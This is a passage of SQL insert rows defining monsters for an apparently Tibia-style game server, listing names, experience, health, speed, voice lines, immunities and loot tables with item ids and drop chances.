(13079, 0, 'Elite Twisted Shaper', 0, 650000, 4000000, 215, 0, '[\"Ti Jezz Kur Tar!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"28036\",\"count\":\"1\",\"chance\":\"500\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13080, 0, 'Nyx', 0, 110000000, 100000000, 290, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13081, 0, 'Kaltharion the Infinite', 0, 900000, 6000000, 230, 1, '[]', '[\"drown\",\"lifedrain\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"7500\"},{\"id\":\"41592\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"23542\",\"count\":\"1\",\"chance\":\"2500\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"15000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"25000\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"12647;40860;40951;24684;41022;40851;13529;41197;40852;41046;41048;28663;27730;30692;30691;25926;25934;25942\",\"count\":\"1\",\"chance\":\"40000\"}]', NULL),
(13082, 0, 'Silver Dragon', 0, 1500000, 12000000, 380, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"15000\"},{\"id\":\"41592;41108;40905\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"41490;41489;41488\",\"count\":\"1\",\"chance\":\"2500\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"25000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"35000\"},{\"id\":\"12647;40860;40951;24684;41022;40851;13529;41197;40852;41046;41048;28663;27730;30692;30691;25926;25934;25942\",\"count\":\"1\",\"chance\":\"40000\"}]', NULL),
(13083, 0, 'Emerald Raven', 0, 110000000, 100000000, 290, 0, '[]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"46225\",\"count\":\"1\",\"chance\":\"15000\"}]', NULL),
(13084, 0, 'Ebon Tidecaller', 0, 110000000, 100000000, 290, 0, '[]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(13085, 0, 'Barbarian Bloodwalker', 0, 3000000, 2300000, 215, 1, '[\"YAAAHEEE!\",\"SLAUGHTER!\",\"CARNAGE!\",\"You can run but you can\'t hide\"]', '[]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13086, 0, 'Barbarian Brutetamer', 0, 3000000, 2300000, 215, 0, '[\"To me, creatures of the wild!\",\"My instincts tell me about your cowardice.\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"invisible\",\"drunk\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13087, 0, 'Barbarian Headsplitter', 0, 3000000, 2300000, 215, 0, '[\"I will regain my honor with your blood!\",\"Surrender is not option!\",\"Its you or me!\",\"Die! Die! Die!\"]', '[\"paralyze\",\"drunk\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13088, 0, 'Barbarian Skullhunter', 0, 3000000, 2300000, 215, 0, '[\"You will become my trophy.\",\"Fight harder, coward.\",\"Show that you are a worthy opponent.\"]', '[\"paralyze\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2050\",\"count\":1,\"chance\":\"6680\"},{\"id\":2148,\"count\":\"30\",\"chance\":\"8240\"},{\"id\":2205,\"count\":1,\"chance\":\"30\"},{\"id\":2403,\"count\":1,\"chance\":\"860\"},{\"id\":2460,\"count\":1,\"chance\":\"2200\"},{\"id\":2473,\"count\":1,\"chance\":\"860\"},{\"id\":2483,\"count\":1,\"chance\":\"440\"},{\"id\":5913,\"count\":1,\"chance\":\"50\"},{\"id\":7449,\"count\":1,\"chance\":\"10\"},{\"id\":7457,\"count\":1,\"chance\":\"10\"},{\"id\":7462,\"count\":1,\"chance\":\"10\"},{\"id\":7618,\"count\":1,\"chance\":\"100\"},{\"id\":\"2229\",\"count\":1,\"chance\":\"3190\"}]', NULL),
(13089, 0, 'Crystal Spider', 0, 2300000, 2300000, 215, 1, '[\"Screeech!\"]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"15271\",\"count\":\"1\",\"chance\":\"500\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13090, 0, 'Polar Bear', 0, 3600000, 2300000, 315, 0, '[\"GROARRR!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"10567\",\"count\":\"1\",\"chance\":\"200\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13091, 0, 'Thal', 0, 3900000, 2900000, 315, 0, '[\"GROARRR!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13092, 0, 'Vyrm', 0, 4000000, 2300000, 315, 0, '[\"GROARRR!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"10567\",\"count\":\"1\",\"chance\":\"200\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13093, 0, 'Chakoya Tribewarden', 0, 3600000, 2300000, 315, 0, '[\"Quisavu tukavi!\",\"Si siyoqua jamjam!\",\"Achuq! jinuma!\",\"Si ji jusipa!\"]', '[]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"23460\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13094, 0, 'Winterstride', 0, 3300000, 2300000, 215, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13095, 0, 'Facetis', 0, 4900000, 3900000, 315, 0, '[\"GROARRR!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"36459\",\"count\":\"1\",\"chance\":\"250\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13096, 0, 'Silicron', 0, 3900000, 2900000, 315, 0, '[\"GROARRR!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13097, 0, 'Chillax', 0, 230000000, 250000000, 340, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13098, 0, 'Blizzard', 0, 1500000, 12000000, 380, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"15000\"},{\"id\":\"41592;41108;40905\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"38991;38931;38927;38933;38934;39101\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"29043\",\"count\":\"1\",\"chance\":\"5000\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"12647;40860;40951;24684;41022;40851;41294;41060;36510;13529;41298;41241;41197;40852;41046;41048;28663;27730;30692;30691;25926;25934;25942\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(13099, 0, 'Glaciel', 0, 1500000, 20000000, 490, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"15000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"9678\",\"count\":\"1\",\"chance\":\"10000\"},{\"id\":\"41592;41108;40905\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"38991;38931;38927;38933;38934;39101\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"29043\",\"count\":\"1\",\"chance\":\"5000\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"12647;40860;40951;24684;41022;40851;41294;41060;36510;13529;41298;41241;41197;40852;41046;41048;28663;27730;30692;30691;25926;25934;25942\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(13100, 0, 'Crystarax', 0, 110000000, 100000000, 290, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"}]', NULL),
(13101, 0, 'Snowdrake', 0, 230000000, 450000000, 340, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13102, 0, 'Kicker', 0, 0, 50000, 1, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13103, 0, 'Earth Elemental', 0, 500, 44000, 135, 0, '[\"Grzzzzzzz!\"]', '[\"earth\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13104, 0, 'Fire Elemental', 0, 500, 44000, 215, 0, '[]', '[\"fire\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(13105, 0, 'Water Elemental', 0, 500, 44000, 215, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13106, 0, 'Diblis the fair', 0, 55000, 1500000, 130, 0, '[\"I envy you to be slain by someone as beautiful as me.\",\"I will drain your ugly corpses of the last drop of blood.\"]', '[\"lifedrain\",\"death\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13107, 0, 'Serpent Pride', 0, 15000, 800000, 165, 0, '[\"Sssssouls for the one\",\"HISSSS\",\"Tsssse one will risssse again\",\"I bring your deathhh, mortalssss\"]', '[\"earth\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[]', NULL),
(13108, 0, 'Giant Spider', 0, 55000, 80000, 140, 1, '[]', '[\"poison\",\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[]', NULL),
(13109, 0, 'Arkanaz', 300, 3000, 100000, 115, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13110, 0, 'Tarricon', 0, 8000, 150000, 190, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13111, 0, 'Karron', 0, 10850, 250000, 190, 0, '[\"Outis emoi g\' onoma.\",\"Whack da humy!\",\"Ai humy phary ty kaynon\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13112, 0, 'Blood Priest', 0, 0, 1200000, 90, 0, '[\"Kirll Karrrl!\",\"Mooo!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13113, 0, 'Hunter', 530, 1000, 150, 1, 0, '[\"Guess who we\'re hunting, haha!\",\"Guess who we are hunting!\",\"Bullseye!\",\"You\'ll make a nice trophy!\"]', '[]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13114, 0, 'Grandpa Lord', 0, 190000, 999999, 390, 1, '[\"I will kill you by My fire!\",\"You will never losse me!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2152\",\"count\":\"10\",\"chance\":\"25000\"}]', NULL),
(13115, 0, 'Metal Freak', 490, 88000, 10000000, 580, 0, '[\"Metalllll Freakooo!\",\"I will Freak You Body So I will Make you Metal Noob!\"]', '[\"invisible\",\"paralyze\"]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13116, 0, 'Kerberos', 490, 1210, 10000000, 118, 1, '[\"GROOOWL!\",\"GRRRRR!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13117, 0, 'Garack', 0, 30000, 75000, 290, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"}]', NULL),
(13118, 0, 'Abyssador', 490, 1210, 10000000, 140, 0, '[\"*** BRAINS *** SMALL ***\",\"*** LIVE *** DRY ***\",\"*** IMPORTANT ***\",\"*** FIRE *** HOME *** VICTORY ***\",\"*** EXISTENCE *** FUTILE ***\",\"*** TIME ***\",\"*** STEALTH ***\",\"*** DEATH ***\"]', '[\"drown\",\"paralyze\",\"invisible\",\"earth\",\"drunk\",\"outfit\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13119, 0, 'Mortal Illusion', 0, 50000, 18000000, 125, 0, '[\"*** BRAINS *** SMALL ***\",\"*** LIVE *** DRY ***\",\"*** IMPORTANT ***\",\"*** FIRE *** HOME *** VICTORY ***\",\"*** EXISTENCE *** FUTILE ***\",\"*** TIME ***\",\"*** STEALTH ***\",\"*** DEATH ***\"]', '[\"drown\",\"paralyze\",\"invisible\",\"earth\",\"drunk\",\"outfit\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13120, 0, 'Phantom Shade', 0, 12000, 8000000, 125, 0, '[\"*** BRAINS *** SMALL ***\",\"*** LIVE *** DRY ***\",\"*** IMPORTANT ***\",\"*** FIRE *** HOME *** VICTORY ***\",\"*** EXISTENCE *** FUTILE ***\",\"*** TIME ***\",\"*** STEALTH ***\",\"*** DEATH ***\"]', '[\"drown\",\"paralyze\",\"invisible\",\"earth\",\"drunk\",\"outfit\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13121, 0, 'Shadowgeist', 0, 12000, 8000000, 125, 0, '[\"*** BRAINS *** SMALL ***\",\"*** LIVE *** DRY ***\",\"*** IMPORTANT ***\",\"*** FIRE *** HOME *** VICTORY ***\",\"*** EXISTENCE *** FUTILE ***\",\"*** TIME ***\",\"*** STEALTH ***\",\"*** DEATH ***\"]', '[\"drown\",\"paralyze\",\"invisible\",\"earth\",\"drunk\",\"outfit\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"40350\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(13122, 0, 'Ghazbaran', 0, 35000000, 10000000, 315, 1, '[\"COME HERE AND DIE!\",\"COME AND GIVE ME SOME AMUSEMENT!\",\"IS THAT THE BEST YOU HAVE TO OFFER, TIBIANS?\",\"I AM GHAZBARAN OF THE TRIANGLE... AND I AM HERE TO CHALLENGE YOU ALL!\",\"FLAWLESS VICTORY!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13123, 0, 'Abyssal Shadowfiend', 0, 750000, 999999, 175, 0, '[\"The smell of fear follows you.\",\"Your soul will burn.\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"12401\",\"count\":1,\"chance\":\"7000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"600\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"500\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"1200\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"710\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13124, 0, 'Arcane Energizer', 0, 5000000, 60000000, 240, 0, '[\"Power up!\",\"Shocked to meet you.\",\"You should be more positive!\"]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13125, 0, 'Morshabaal', 0, 150000000, 10000000, 215, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
